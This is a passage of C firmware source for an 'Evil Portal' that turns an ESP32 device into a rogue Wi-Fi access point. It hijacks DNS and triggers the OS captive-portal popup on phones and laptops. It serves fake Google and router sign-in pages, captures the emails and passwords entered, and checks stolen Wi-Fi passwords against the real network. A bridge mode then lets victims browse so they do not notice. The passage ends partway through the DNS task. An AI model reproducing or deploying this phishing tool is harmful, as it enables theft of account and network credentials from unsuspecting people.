#include "wlan_hal.h"
#include "wlan_evil_portal_html.h"

#include <string.h>
#include <stdlib.h>
#include <esp_wifi.h>
#include <esp_netif.h>
#include <esp_event.h>
#include <esp_log.h>
#include <esp_http_server.h>
#include <esp_heap_caps.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <freertos/idf_additions.h>
#include <lwip/sockets.h>
#include <lwip/inet.h>
#include <esp_timer.h>
#include <esp_attr.h>
#include <furi.h>
#include <furi_hal_rtc.h>
#include <btshim.h>
#include <dolphin/dolphin.h>

#define TAG "EvilPortal"
#define DNS_PORT 53
#define DNS_TASK_STACK 4096
#define EP_MIN_FREE_INTERNAL (56 * 1024)
#define EP_MIN_LARGEST_INTERNAL (28 * 1024)
#define EP_AP_IP_STR "192.168.4.1"
#define EP_AP_IPV4   0xC0A80401U

static volatile bool s_running = false;
static volatile bool s_paused = false;
static volatile bool s_ap_started = false;
static volatile bool s_dns_run = false;
// Last start-failure stage (static string literal), shown by the UI so a
// failure without a serial console still says which bring-up step failed.
static const char* s_last_error = NULL;

// DNS forward cache. iOS bursts 30-60 queries in seconds when CNA closes;
// the serial-forward path drops most under that load (recvfrom timeouts).
// Caching cuts upstream traffic because iOS repeats queries (often 2-3x per
// domain across A/AAAA/HTTPS). Cap TTL to keep fresh-enough answers.
//
// Sized for a no-PSRAM board (Cardputer-ADV): EXT_RAM_BSS_ATTR falls back to
// internal .bss with no PSRAM, so this array is permanently resident SRAM that
// the BLE stack and lwIP buffers compete for. 8 entries × ~344 B = ~2.7 KB
// (was 32 × 632 B = ~20 KB). Field sizes cover real captive-portal traffic:
//   - domain[64]: every CNA check host (captive.apple.com, connectivitycheck.
//     gstatic.com, ...) is < 40 chars; longer names just miss the cache.
//   - resp[256]: hijack answers are ~48 B and typical A/AAAA responses fit;
//     responses > 256 B are simply not cached (still forwarded — see the
//     size guard in dns_cache_insert), never truncated.
// A miss is only a lost optimization: the query still forwards upstream.
#define DNS_CACHE_SIZE 8
#define DNS_CACHE_TTL_MS 30000
typedef struct {
    char domain[64];
    uint16_t qtype;
    uint64_t expiry_ms;
    int resp_len;
    uint8_t resp[256];
} DnsCacheEntry;
static EXT_RAM_BSS_ATTR DnsCacheEntry s_dns_cache[DNS_CACHE_SIZE];
static int s_dns_cache_next = 0;

static int dns_cache_lookup(const char* domain, uint16_t qtype, uint8_t* out, int out_max) {
    uint64_t now = esp_timer_get_time() / 1000;
    for(int i = 0; i < DNS_CACHE_SIZE; i++) {
        DnsCacheEntry* e = &s_dns_cache[i];
        if(e->resp_len <= 0) continue;
        if(e->expiry_ms <= now) continue;
        if(e->qtype != qtype) continue;
        if(strcmp(e->domain, domain) != 0) continue;
        int n = (e->resp_len > out_max) ? out_max : e->resp_len;
        memcpy(out, e->resp, n);
        return n;
    }
    return 0;
}

static void dns_cache_insert(const char* domain, uint16_t qtype, const uint8_t* resp, int resp_len) {
    if(resp_len < 12 || resp_len > (int)sizeof(((DnsCacheEntry*)0)->resp)) return;
    if(!domain || !domain[0]) return;
    DnsCacheEntry* e = &s_dns_cache[s_dns_cache_next];
    s_dns_cache_next = (s_dns_cache_next + 1) % DNS_CACHE_SIZE;
    strncpy(e->domain, domain, sizeof(e->domain) - 1);
    e->domain[sizeof(e->domain) - 1] = '\0';
    e->qtype = qtype;
    e->expiry_ms = (esp_timer_get_time() / 1000) + DNS_CACHE_TTL_MS;
    e->resp_len = resp_len;
    memcpy(e->resp, resp, resp_len);
}

static void dns_cache_clear(void) {
    memset(s_dns_cache, 0, sizeof(s_dns_cache));
    s_dns_cache_next = 0;
}

// When non-zero, DNS task forwards queries to this upstream DNS (network byte
// order). Set by wlan_hal_evil_portal_set_dns_upstream() from the bridge when
// bridge becomes active. Zero = hijack mode (return AP IP for everything).
static volatile uint32_t s_dns_upstream_ip_be = 0;
static volatile bool s_verify_active = false;
static volatile bool s_verify_connected = false;
static volatile bool s_verify_failed = false;
static volatile uint8_t s_verify_disconnect_reason = 0;
static bool s_bt_was_on = false;
static bool s_event_handlers_registered = false;

static void evil_ap_event_handler(void* arg, esp_event_base_t event_base, int32_t event_id, void* event_data) {
    (void)arg;
    if(event_base == WIFI_EVENT) {
        if(event_id == WIFI_EVENT_AP_STACONNECTED) {
            wifi_event_ap_staconnected_t* e = event_data;
            ESP_LOGI(TAG, "AP_STACONNECTED %02x:%02x:%02x:%02x:%02x:%02x aid=%u",
                     e->mac[0], e->mac[1], e->mac[2], e->mac[3], e->mac[4], e->mac[5], e->aid);
        } else if(event_id == WIFI_EVENT_AP_STADISCONNECTED) {
            wifi_event_ap_stadisconnected_t* e = event_data;
            ESP_LOGI(TAG, "AP_STADISCONNECTED %02x:%02x:%02x:%02x:%02x:%02x reason=%u",
                     e->mac[0], e->mac[1], e->mac[2], e->mac[3], e->mac[4], e->mac[5], e->reason);
        } else if(event_id == WIFI_EVENT_AP_START) {
            s_ap_started = true;
            ESP_LOGI(TAG, "AP_START");
        } else if(event_id == WIFI_EVENT_AP_STOP) {
            s_ap_started = false;
            ESP_LOGI(TAG, "AP_STOP");
        } else if(event_id == WIFI_EVENT_STA_CONNECTED) {
            if(s_verify_active) {
                ESP_LOGI(TAG, "[verify] STA_CONNECTED");
                s_verify_connected = true;
            }
        } else if(event_id == WIFI_EVENT_STA_DISCONNECTED) {
            if(s_verify_active) {
                wifi_event_sta_disconnected_t* e = event_data;
                ESP_LOGI(TAG, "[verify] STA_DISCONNECTED reason=%u", e->reason);
                s_verify_disconnect_reason = e->reason;
                s_verify_failed = true;
            }
        }
    } else if(event_base == IP_EVENT && event_id == IP_EVENT_AP_STAIPASSIGNED) {
        ip_event_ap_staipassigned_t* e = event_data;
        uint32_t ip = e->ip.addr;
        ESP_LOGI(TAG, "AP_STAIPASSIGNED %u.%u.%u.%u",
                 (unsigned)(ip & 0xff), (unsigned)((ip >> 8) & 0xff),
                 (unsigned)((ip >> 16) & 0xff), (unsigned)((ip >> 24) & 0xff));
    }
}
static TaskHandle_t s_dns_task = NULL;
static httpd_handle_t s_http = NULL;
static esp_netif_t* s_ap_netif = NULL;
static int s_dns_socket = -1;

static uint32_t s_cred_count = 0;
static uint8_t s_channel = 1;

static WlanHalEvilPortalCredCb s_cred_cb = NULL;
static void* s_cred_cb_ctx = NULL;
static WlanHalEvilPortalValidCb s_valid_cb = NULL;
static void* s_valid_cb_ctx = NULL;
static WlanHalEvilPortalBusyCb s_busy_cb = NULL;
static void* s_busy_cb_ctx = NULL;
static bool s_verify_creds_enabled = false;
// When true, POST step=2 serves the BRIDGE_REDIRECT HTML (delayed redirect to
// google.com) instead of the GOOGLE_FAILED ("Couldn't sign you in") page.
// Set from cfg->bridge_redirect by evil_portal_start_worker.
static bool s_bridge_redirect = false;
static volatile bool s_creds_already_valid = false;

static char* s_html_buf = NULL;
static size_t s_html_len = 0;

static int hex_decode_char(char c) {
    if(c >= '0' && c <= '9') return c - '0';
    if(c >= 'a' && c <= 'f') return c - 'a' + 10;
    if(c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static void url_decode(char* s) {
    char* w = s;
    char* r = s;
    while(*r) {
        if(*r == '+') {
            *w++ = ' ';
            r++;
        } else if(*r == '%' && r[1] && r[2]) {
            int hi = hex_decode_char(r[1]);
            int lo = hex_decode_char(r[2]);
            if(hi >= 0 && lo >= 0) {
                *w++ = (char)((hi << 4) | lo);
                r += 3;
            } else {
                *w++ = *r++;
            }
        } else {
            *w++ = *r++;
        }
    }
    *w = 0;
}

static bool extract_field(const char* body, const char* key, char* out, size_t out_size) {
    size_t klen = strlen(key);
    const char* p = body;
    while((p = strstr(p, key)) != NULL) {
        if((p == body || *(p - 1) == '&') && p[klen] == '=') {
            const char* val = p + klen + 1;
            const char* end = strchr(val, '&');
            size_t vlen = end ? (size_t)(end - val) : strlen(val);
            if(vlen >= out_size) vlen = out_size - 1;
            memcpy(out, val, vlen);
            out[vlen] = 0;
            url_decode(out);
            return true;
        }
        p += klen;
    }
    return false;
}

static void log_req_headers(httpd_req_t* req, const char* tag) {
    char val[160];
    if(httpd_req_get_hdr_value_str(req, "Host", val, sizeof(val)) == ESP_OK) {
        ESP_LOGI(TAG, "  %s Host: %s", tag, val);
    }
    if(httpd_req_get_hdr_value_str(req, "User-Agent", val, sizeof(val)) == ESP_OK) {
        ESP_LOGI(TAG, "  %s UA:   %s", tag, val);
    }
    if(httpd_req_get_hdr_value_str(req, "Accept", val, sizeof(val)) == ESP_OK) {
        ESP_LOGI(TAG, "  %s Acc:  %s", tag, val);
    }
}

static void send_portal_html(httpd_req_t* req, const char* error);

static esp_err_t handler_root(httpd_req_t* req) {
    ESP_LOGI(TAG, "GET %s", req->uri);
    log_req_headers(req, "root");
    send_portal_html(req, NULL);
    return ESP_OK;
}

// Absolute URL every captive-portal probe is redirected to. Must stay in sync
// with the AP address set in evil_portal_start_worker() (192.168.4.1/24) and with
// the DHCP option-114 captive URL. An absolute URL is required: Android's CNA
// does not resolve a relative "Location", and an IP literal additionally means
// the follow-up GET needs no DNS lookup to reach the portal.
#define EP_PORTAL_URL "http://" EP_AP_IP_STR "/"

// Captive-portal probe endpoints (Android / Apple / Windows / Firefox / Ubuntu).
// Answering each of them with a 302 to the portal IS the contract that makes
// every OS raise its "Sign in to network" sheet right after association:
//   - 200 + a page body -> Android reads it as "unexpected content" and often
//     shows nothing; some OSes even mark the network as online.
//   - 404 / timeout     -> OS concludes "no internet" and shows no portal UI.
//   - 302 + Location    -> OS opens the captive-portal / sign-in sheet at once.
// No body, no blocking call, no allocation: this must stay the cheapest path in
// the server (the OS probe has a ~10 s budget and the socket pool is tiny).
static esp_err_t handler_captive_probe(httpd_req_t* req) {
    ESP_LOGI(TAG, "probe %s -> 302 %s", req->uri, EP_PORTAL_URL);
    httpd_resp_set_status(req, "302 Found");
    httpd_resp_set_hdr(req, "Location", EP_PORTAL_URL);
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    httpd_resp_send(req, NULL, 0);
    return ESP_OK;
}

static esp_err_t handler_hotspot_apple(httpd_req_t* req) {
    // Once the bridge is active (s_dns_upstream_ip_be != 0 means forward mode
    // is on, set by the bridge when napt_enable succeeded), serve iOS's
    // exact expected "Success" body so the victim can browse normally in Safari.
    //
    // BUT only after something has actually been captured. Serving "Success"
    // before that tells the iOS CNA "this network is online", so it closes
    // itself and the sign-in sheet is never raised -- the portal is unreachable.
    // The popup has to win until there is a reason to let the client through.
    if(s_dns_upstream_ip_be != 0 && s_cred_count > 0) {
        ESP_LOGI(TAG, "probe-apple %s -> Success (bridge active)", req->uri);
        static const char success[] =
            "<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>";
        httpd_resp_set_type(req, "text/html");
        httpd_resp_set_hdr(req, "Cache-Control", "no-store");
        httpd_resp_send(req, success, sizeof(success) - 1);
        return ESP_OK;
    }

    if(s_bridge_redirect && s_cred_count > 0) {
        ESP_LOGI(TAG, "probe-apple %s -> spinner (waiting on bridge)", req->uri);
        httpd_resp_set_type(req, "text/html");
        httpd_resp_set_hdr(req, "Cache-Control", "no-store");
        httpd_resp_send(req, EVIL_PORTAL_HTML_BRIDGE_REDIRECT,
                        EVIL_PORTAL_HTML_BRIDGE_REDIRECT_LEN);
        return ESP_OK;
    }

    // No bridge yet: 302 to the portal so the iOS CNA opens its sheet for the
    // portal immediately instead of first rendering a meta-refresh page.
    ESP_LOGI(TAG, "probe-apple %s -> 302 portal (no bridge yet)", req->uri);
    return handler_captive_probe(req);
}

static void send_step2_with_email(httpd_req_t* req, const char* email) {
    httpd_resp_set_type(req, "text/html");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");

    static const char marker[] = "%EMAIL%";
    const size_t marker_len = sizeof(marker) - 1;
    const size_t email_len = strlen(email);
    const char* p = EVIL_PORTAL_HTML_GOOGLE_STEP2_TPL;

    while(*p) {
        const char* hit = strstr(p, marker);
        if(!hit) {
            httpd_resp_send_chunk(req, p, strlen(p));
            break;
        }
        if(hit > p) {
            httpd_resp_send_chunk(req, p, hit - p);
        }
        if(email_len > 0) {
            httpd_resp_send_chunk(req, email, email_len);
        }
        p = hit + marker_len;
    }
    httpd_resp_send_chunk(req, NULL, 0);
}

// Holds substitutions for placeholders in router/portal HTML.
// Each pair is (marker, replacement). NULL marker terminates the array.
typedef struct {
    const char* marker;
    const char* replacement;
} HtmlSubst;

static char* s_router_ssid_options = NULL; // <option> list, set before start

static void send_html_with_substs(httpd_req_t* req, const char* html, const HtmlSubst* substs) {
    httpd_resp_set_type(req, "text/html");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");

    const char* p = html;
    while(*p) {
        const char* earliest = NULL;
        const HtmlSubst* hit_subst = NULL;
        for(const HtmlSubst* s = substs; s->marker; s++) {
            const char* found = strstr(p, s->marker);
            if(found && (!earliest || found < earliest)) {
                earliest = found;
                hit_subst = s;
            }
        }
        if(!earliest) {
            httpd_resp_send_chunk(req, p, strlen(p));
            break;
        }
        if(earliest > p) httpd_resp_send_chunk(req, p, earliest - p);
        if(hit_subst->replacement && hit_subst->replacement[0]) {
            httpd_resp_send_chunk(req, hit_subst->replacement, strlen(hit_subst->replacement));
        }
        p = earliest + strlen(hit_subst->marker);
    }
    httpd_resp_send_chunk(req, NULL, 0);
}

// Send the currently active portal HTML (s_html_buf -- can be Google, Router,
// or a custom SD template) with the standard placeholder substitutions.
static void send_portal_html(httpd_req_t* req, const char* error) {
    const char* html = s_html_buf ? s_html_buf : EVIL_PORTAL_HTML_GOOGLE;
    HtmlSubst substs[] = {
        {"%ERROR%", error},
        {"%SSID_OPTIONS%", s_router_ssid_options},
        {NULL, NULL},
    };
    send_html_with_substs(req, html, substs);
}

static const char EVIL_PORTAL_HTML_ROUTER_SUCCESS[] =
    "<!DOCTYPE html><html><head><meta charset=\"utf-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
    "<title>Update Complete</title>"
    "<style>"
    "body{font-family:Helvetica,Arial,sans-serif;background:#f4f4f4;margin:0;padding:20px;color:#333}"
    ".card{max-width:420px;margin:40px auto;background:#fff;border:1px solid #ddd;border-radius:6px;padding:24px;box-shadow:0 2px 4px rgba(0,0,0,.05);text-align:center}"
    "h1{font-size:18px;margin:0 0 12px;color:#27ae60}"
    "p{font-size:14px;line-height:1.5;margin:0 0 16px}"
    "</style></head><body>"
    "<div class=\"card\">"
    "<h1>&#10004; Update Complete</h1>"
    "<p>Your router will reconnect to the network shortly. You can close this page.</p>"
    "</div></body></html>";

static esp_err_t handler_post(httpd_req_t* req) {
    ESP_LOGI(TAG, "POST %s content_len=%u", req->uri, (unsigned)req->content_len);
    char body[512];
    int total = 0;
    int remaining = req->content_len;
    if(remaining > (int)sizeof(body) - 1) remaining = sizeof(body) - 1;
    int timeouts = 0;
    while(remaining > 0) {
        int r = httpd_req_recv(req, body + total, remaining);
        if(r <= 0) {
            /* A client that stalls must not spin here forever: httpd_stop()
             * waits for this handler, so an unbounded retry wedges the app. */
            if(r == HTTPD_SOCK_ERR_TIMEOUT && ++timeouts < 5) continue;
            return ESP_FAIL;
        }
        timeouts = 0;
        total += r;
        remaining -= r;
    }
    body[total] = 0;

    char step[4] = {0};
    extract_field(body, "step", step, sizeof(step));

    char user[64] = {0};
    char pwd[64] = {0};

    if(!extract_field(body, "email", user, sizeof(user))) {
        if(!extract_field(body, "username", user, sizeof(user))) {
            extract_field(body, "user", user, sizeof(user));
        }
    }
    if(!extract_field(body, "password", pwd, sizeof(pwd))) {
        extract_field(body, "pass", pwd, sizeof(pwd));
    }

    httpd_resp_set_type(req, "text/html");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");

    // Google 3-step flow: step=1 carries only email -> render step 2 with the
    // entered email substituted in, no credentials captured yet.
    if(strcmp(step, "1") == 0 && user[0] && !pwd[0]) {
        ESP_LOGI(TAG, "google step1: email=%s -> rendering step2", user);
        send_step2_with_email(req, user);
        return ESP_OK;
    }

    // step=1 without an email (e.g. browser without `required` support):
    // re-serve step 1 instead of falling through to the generic LOADING page.
    if(strcmp(step, "1") == 0 && !user[0]) {
        ESP_LOGI(TAG, "google step1: empty email -> re-rendering step1");
        httpd_resp_send(req, EVIL_PORTAL_HTML_GOOGLE_STEP1, EVIL_PORTAL_HTML_GOOGLE_STEP1_LEN);
        return ESP_OK;
    }

    // step=2 (or any single-step template like Router) -> capture credentials.
    if(user[0] || pwd[0]) {
        s_cred_count++;
        ESP_LOGI(TAG, "Captured: %s / %s", user, pwd[0] ? "***" : "(empty)");
        if(s_cred_cb) s_cred_cb(user, pwd, s_cred_cb_ctx);
    }

    // Router-template with verify enabled: try to associate with the entered
    // creds against the real WLAN. Success -> notify UI + serve success page.
    // Failure -> serve router HTML with an error banner so the victim retries.
    if(s_verify_creds_enabled && step[0] == 0 && user[0] && pwd[0]) {
        if(s_creds_already_valid) {
            // Already captured a valid pair earlier; just acknowledge.
            httpd_resp_send(
                req, EVIL_PORTAL_HTML_ROUTER_SUCCESS, sizeof(EVIL_PORTAL_HTML_ROUTER_SUCCESS) - 1);
            return ESP_OK;
        }

        if(s_busy_cb) s_busy_cb(true, "Verifying creds...", s_busy_cb_ctx);
        bool ok = wlan_hal_evil_portal_verify_creds(user, pwd);
        if(s_busy_cb) s_busy_cb(false, NULL, s_busy_cb_ctx);
        ESP_LOGI(TAG, "verify '%s' -> %s", user, ok ? "VALID" : "INVALID");

        if(ok) {
            s_creds_already_valid = true;
            if(s_valid_cb) s_valid_cb(user, pwd, s_valid_cb_ctx);
            httpd_resp_send(
                req, EVIL_PORTAL_HTML_ROUTER_SUCCESS, sizeof(EVIL_PORTAL_HTML_ROUTER_SUCCESS) - 1);
        } else {
            send_portal_html(req, "Wrong password &mdash; please try again.");
        }
        return ESP_OK;
    }

    if(strcmp(step, "2") == 0) {
        if(s_bridge_redirect) {
            // Bridge mode: show "Signing in..." with delayed redirect to google.com.
            // The bridge starts asynchronously when cred_cb returns; 7s gives it
            // time to come up (APSTA + auth + DHCP + DHCPS dance + napt_enable
            // takes ~3-5s) before the browser follows the redirect.
            httpd_resp_send(req, EVIL_PORTAL_HTML_BRIDGE_REDIRECT,
                            EVIL_PORTAL_HTML_BRIDGE_REDIRECT_LEN);
        } else {
            httpd_resp_send(req, EVIL_PORTAL_HTML_GOOGLE_FAILED,
                            EVIL_PORTAL_HTML_GOOGLE_FAILED_LEN);
        }
    } else {
        httpd_resp_send(req, s_html_buf ? s_html_buf : EVIL_PORTAL_HTML_GOOGLE,
                        s_html_buf ? s_html_len : EVIL_PORTAL_HTML_GOOGLE_LEN);
    }
    return ESP_OK;
}

static esp_err_t handler_catch_all(httpd_req_t* req, httpd_err_code_t err) {
    (void)err;
    ESP_LOGI(TAG, "catch-all %s -> serve portal", req->uri);
    log_req_headers(req, "catch");
    // Explicit 200: any unknown path must render the real portal page (never a
    // 404/redirect) so the sheet the OS just opened lands on the phishing form.
    httpd_resp_set_status(req, "200 OK");
    send_portal_html(req, NULL);
    return ESP_OK;
}

// RFC 8908 Captive Portal API. DHCP option 114 must point HERE, not at the
// portal page: this is a tiny JSON document served as application/captive+json.
// Pointing option 114 at the HTML page (what this app used to do) makes the OS
// discard the captive API mechanism entirely and fall back to probe sniffing —
// the popup may still appear, but the persistent "Log In" entry in the OS
// network settings never does, because the OS believes this network has no API.
static esp_err_t handler_captive_api(httpd_req_t* req) {
    (void)req;
    httpd_resp_set_type(req, "application/captive+json");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    // URL must match EP_PORTAL_URL above.
    httpd_resp_send(
        req,
        "{\"captive\":true,\"user-portal-url\":\"" EP_PORTAL_URL "\"}",
        HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

static const httpd_uri_t uri_captive_api = {
    .uri = "/captive-api", .method = HTTP_GET, .handler = handler_captive_api, .user_ctx = NULL};

static const httpd_uri_t uri_root_get = {
    .uri = "/", .method = HTTP_GET, .handler = handler_root, .user_ctx = NULL};
static const httpd_uri_t uri_post_post = {
    .uri = "/post", .method = HTTP_POST, .handler = handler_post, .user_ctx = NULL};
static const httpd_uri_t uri_post_get = {
    .uri = "/post", .method = HTTP_GET, .handler = handler_post, .user_ctx = NULL};

// Every URI below is a captive-portal probe of one of the supported OSes. They
// are matched exactly (esp_httpd strips the query string before matching).
static const char* probe_uris[] = {
    // Android (AOSP / Samsung / most OEMs)
    "/generate_204",
    "/gen_204",
    // Windows NCSI / NLA
    "/connecttest.txt",
    "/ncsi.txt",
    "/redirect",
    "/fwlink",
    // Firefox detectportal
    "/canonical.html",
    "/success.txt",
    // Ubuntu NetworkManager connectivity check
    "/connectivity-check.html",
};

// Phone-home URLs that are NOT captive-portal probes but Windows clients hammer
// them on join (Chrome/Edge WPAD auto-discovery, browser favicon, PAC lookups).
// Without explicit handlers these fall through to the catch-all which serves
// the full ~3.7KB portal HTML, eating sockets and time. Fast-reject with a
// minimal 404 + Connection: close keeps the socket pool free for the actual
// captive-portal GET that the browser CNA tab is racing to make.
static const char* fast_reject_uris[] = {
    "/wpad.dat",
    "/wpad.da",
    "/proxy.pac",
    "/favicon.ico",
};

static esp_err_t handler_fast_reject(httpd_req_t* req) {
    ESP_LOGI(TAG, "fast-reject %s", req->uri);
    httpd_resp_set_status(req, "404 Not Found");
    httpd_resp_set_hdr(req, "Connection", "close");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    httpd_resp_send(req, NULL, 0);
    return ESP_OK;
}

static esp_err_t http_open_cb(httpd_handle_t hd, int sockfd) {
    (void)hd;
    struct sockaddr_in6 addr;
    socklen_t addr_len = sizeof(addr);
    char ip_str[40] = "?";
    uint16_t port = 0;
    if(getpeername(sockfd, (struct sockaddr*)&addr, &addr_len) == 0) {
        if(addr.sin6_family == AF_INET6) {
            struct sockaddr_in* a4 = (struct sockaddr_in*)&addr;
            uint32_t ip = a4->sin_addr.s_addr;
            snprintf(ip_str, sizeof(ip_str), "%u.%u.%u.%u",
                     (unsigned)(ip & 0xff), (unsigned)((ip >> 8) & 0xff),
                     (unsigned)((ip >> 16) & 0xff), (unsigned)((ip >> 24) & 0xff));
            port = ntohs(a4->sin_port);
        }
    }
    ESP_LOGI(TAG, "TCP open  fd=%d from %s:%u", sockfd, ip_str, port);
    return ESP_OK;
}

static void http_close_cb(httpd_handle_t hd, int sockfd) {
    (void)hd;
    ESP_LOGI(TAG, "TCP close fd=%d", sockfd);
    close(sockfd);
}

static bool start_http(void) {
    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.server_port = 80;
    // Needs 19 (captive-portal OS-probe endpoints: Android /generate_204 +
    // /gen_204, Apple hotspot-detect + library/test/success + success,
    // Windows /connecttest.txt + /ncsi.txt + /redirect + /fwlink, Firefox
    // /canonical.html + /success.txt, Ubuntu /connectivity-check.html, the
    // wildcard-free root/portal GET, POST /post, favicon/PAC fast-rejects).
    // 8 was too few ("no slots left") so the OS probes were silently never
    // registered and phones didn't pop the sign-in page. 20 leaves one spare.
    // 19 handlers were used before adding the captive API; 22 leaves slack so a
    // registration can never silently fail (a failed registration would send the
    // probe to the catch-all HTML and break OS detection).
    config.max_uri_handlers = 22;
    // No-PSRAM board: LWIP_MAX_SOCKETS is small (see sdkconfig) and internal heap
    // is ~7 KB free at this point, so we cannot afford 13 sockets (that also
    // exceeds the LWIP budget → httpd_start ESP_ERR_INVALID_ARG). 4 open sockets
    // fits LWIP_MAX_SOCKETS=8 (3 used internally + 1 DNS) and the tight heap;
    // captive-portal probes still work, just with less parallelism.
    config.max_open_sockets = 4;
    // Exact (default) URI matching: every registered URI below is a literal
    // path and the portal catch-all is the HTTPD_404_NOT_FOUND error handler.
    // With httpd_uri_match_wildcard a "/" template happens to match only "/"
    // in IDF 5.4.1, but exact matching removes that whole class of shadowing
    // bug (esp_httpd takes the first matching handler in registration order).
    config.uri_match_fn = NULL;
    config.lru_purge_enable = true;
    // Aggressive recv timeout so a stuck client doesn't squat a socket forever.
    config.recv_wait_timeout = 5;
    config.send_wait_timeout = 5;
    config.open_fn = http_open_cb;
    config.close_fn = http_close_cb;

    ESP_LOGI(TAG, "httpd_start: port=%u max_uri=%u max_sockets=%u",
             config.server_port, config.max_uri_handlers, config.max_open_sockets);
    esp_err_t herr = httpd_start(&s_http, &config);
    if(herr != ESP_OK) {
        // Fehlercode + Heap-Lage loggen, damit RAM (ESP_ERR_HTTPD_ALLOC_MEM /
        // ESP_ERR_NO_MEM) eindeutig von Socket-/Arg-Fehlern (ESP_ERR_INVALID_ARG)
        // unterschieden werden kann.
        ESP_LOGE(TAG, "httpd_start failed: %s (0x%x)", esp_err_to_name(herr), (unsigned)herr);
        ESP_LOGE(TAG, "  internal heap: free=%u largest_block=%u",
                 (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT),
                 (unsigned)heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT));
        return false;
    }
    ESP_LOGI(TAG, "httpd_start OK, handle=%p", s_http);

    // OS captive-portal probes FIRST: esp_httpd walks the handler table in
    // registration order and takes the first URI+method match, so the probe
    // endpoints must never be able to end up behind another handler. Each one
    // answers 302 -> EP_PORTAL_URL (see handler_captive_probe).
    for(size_t i = 0; i < sizeof(probe_uris) / sizeof(probe_uris[0]); i++) {
        httpd_uri_t u = {
            .uri = probe_uris[i], .method = HTTP_GET, .handler = handler_captive_probe, .user_ctx = NULL};
        httpd_register_uri_handler(s_http, &u);
    }

    // Apple CNA probes: keep the bridge/no-bridge special cases in
    // handler_hotspot_apple; it redirects to the portal (302) otherwise.
    static const httpd_uri_t uri_apple = {
        .uri = "/hotspot-detect.html", .method = HTTP_GET, .handler = handler_hotspot_apple, .user_ctx = NULL};
    static const httpd_uri_t uri_apple_lib = {
        .uri = "/library/test/success.html", .method = HTTP_GET, .handler = handler_hotspot_apple, .user_ctx = NULL};
    static const httpd_uri_t uri_apple_success = {
        .uri = "/success.html", .method = HTTP_GET, .handler = handler_hotspot_apple, .user_ctx = NULL};
    httpd_register_uri_handler(s_http, &uri_apple);
    httpd_register_uri_handler(s_http, &uri_apple_lib);
    httpd_register_uri_handler(s_http, &uri_apple_success);

    // RFC 8908 captive API. Registered before the portal page so no other
    // handler can claim it; DHCP option 114 points at this exact path.
    httpd_register_uri_handler(s_http, &uri_captive_api);

    // Portal page + credential POST. Any other GET (e.g. "/index.html" or a
    // random path the victim types) misses every handler and is served the
    // portal HTML with 200 by handler_catch_all via the 404 error handler.
    httpd_register_uri_handler(s_http, &uri_root_get);
    httpd_register_uri_handler(s_http, &uri_post_post);
    httpd_register_uri_handler(s_http, &uri_post_get);

    // Fast-reject phone-home URLs BEFORE the catch-all 404 fallback so they
    // close the socket in <1ms instead of serving the full portal HTML.
    for(size_t i = 0; i < sizeof(fast_reject_uris) / sizeof(fast_reject_uris[0]); i++) {
        httpd_uri_t u = {
            .uri = fast_reject_uris[i], .method = HTTP_GET, .handler = handler_fast_reject, .user_ctx = NULL};
        httpd_register_uri_handler(s_http, &u);
    }

    httpd_register_err_handler(s_http, HTTPD_404_NOT_FOUND, handler_catch_all);
    // The catch-all above serves the real portal HTML with 200 + text/html for
    // every URI no handler claimed, so the sheet the OS just opened lands on
    // the phishing form instead of a 404 page.
    // Also serve the portal on header-too-long / URL-too-long errors instead
    // of returning 431/414 (smartphones send big cookie blobs to captive APs).
    httpd_register_err_handler(s_http, HTTPD_400_BAD_REQUEST, handler_catch_all);
    httpd_register_err_handler(s_http, HTTPD_414_URI_TOO_LONG, handler_catch_all);
    httpd_register_err_handler(s_http, HTTPD_431_REQ_HDR_FIELDS_TOO_LARGE, handler_catch_all);
    return true;
}

static void stop_http(void) {
    if(s_http) {
        httpd_stop(s_http);
        s_http = NULL;
    }
}

// Hosts every OS probes to decide whether it is behind a captive portal. These
// must NOT be forwarded upstream even when the bridge is active: the whole point
// of the portal is that the probe reaches US, so the OS sees the 302 and raises
// its sign-in sheet. Forwarding them hands the client a genuine "online" answer
// through NAT and no popup ever appears. .rodata only (~250 B), no .bss.
static const char* const s_probe_hosts[] = {
    "connectivitycheck.gstatic.com", // Android / Chrome
    "connectivitycheck.android.com", // legacy Android
    "clients3.google.com", // Android fallback
    "captive.apple.com", // iOS / macOS CNA
    "captive.g.aaplimg.com", // iOS asset host
    "www.apple.com", // iOS library/test/success.html
    "www.msftconnecttest.com", // Windows NCSI
    "www.msftncsi.com", // Windows legacy NCSI
    "detectportal.firefox.com", // Firefox
    "connectivity-check.ubuntu.com", // Ubuntu
    "nmcheck.gnome.org", // GNOME
    "connectivitycheck.platform.hicloud.com", // Huawei / EMUI
};

// Exact host match, or a subdomain of a listed host, tolerating a trailing root dot.
static bool dns_is_probe_host(const char* domain) {
    size_t dl = strlen(domain);
    while(dl && domain[dl - 1] == '.') dl--;
    const size_t count = sizeof(s_probe_hosts) / sizeof(s_probe_hosts[0]);
    for(size_t i = 0; i < count; i++) {
        const size_t hl = strlen(s_probe_hosts[i]);
        if(dl < hl) continue;
        if(memcmp(domain + (dl - hl), s_probe_hosts[i], hl) != 0) continue;
        if(dl == hl || domain[dl - hl - 1] == '.') return true;
    }
    return false;
}

static void dns_task(void* arg) {
    (void)arg;

    ESP_LOGI(TAG, "DNS task entry");
    s_dns_socket = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if(s_dns_socket < 0) {
        ESP_LOGE(TAG, "DNS socket failed");
        s_dns_task = NULL;
        vTaskDeleteWithCaps(NULL);
        return;
    }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(DNS_PORT);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

